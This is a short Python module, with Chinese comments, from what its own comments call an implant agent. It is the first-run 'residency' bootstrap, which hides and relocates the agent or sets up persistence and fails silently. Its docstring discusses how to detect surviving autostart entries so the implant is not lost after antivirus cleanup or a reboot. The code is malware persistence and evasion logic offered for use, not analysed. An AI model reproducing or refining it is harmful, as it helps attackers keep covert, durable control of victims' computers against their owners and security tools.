# -*- coding: utf-8 -*-
"""首次驻留自举（自 agent_core 拆出，腾出主循环行数以容纳 F2/F3/F9）。"""


import sys

from . import ops


def bootstrap_residency(agent):
    """按构建期配置在首次运行时自动完成驻留动作。

    失败一律静默：驻留是加分项，不能因为权限不足导致植入体不干活。

    判据必须是「真实持久化点是否还在」（ops.already_resident），
    而不是「痕迹文件是否存在」。后者只是台账：
        * 台账被清理工具删掉、自启动项却还在 -> 误判「没装过」->
          重复安装，机器上堆出多个启动项与多份启动目录副本；
        * 台账在、自启动项已被杀软摘掉 -> 误判「装好了」-> 永不补装，
          重启即失联。
    C# 侧（YjAgent.AutoReside）对此有同样的结论：用实际位置判断，
    不用落标记文件。
    """
    try:
        if ops.already_resident():
            if agent.cfg.get("debug"):
                sys.stderr.write("[agent] bootstrap: 已驻留，跳过\n")
            return
        if agent.cfg.get("autohide"):
            ops.hide_and_relocate()
            return
        if agent.cfg.get("autopersist"):
            ops.persist(agent.cfg.get("persist_method") or "auto")
    except Exception as exc:
        if agent.cfg.get("debug"):
            sys.stderr.write("[agent] bootstrap: %s\n" % exc)

# --------------------------------------------------------- 常驻看护 --
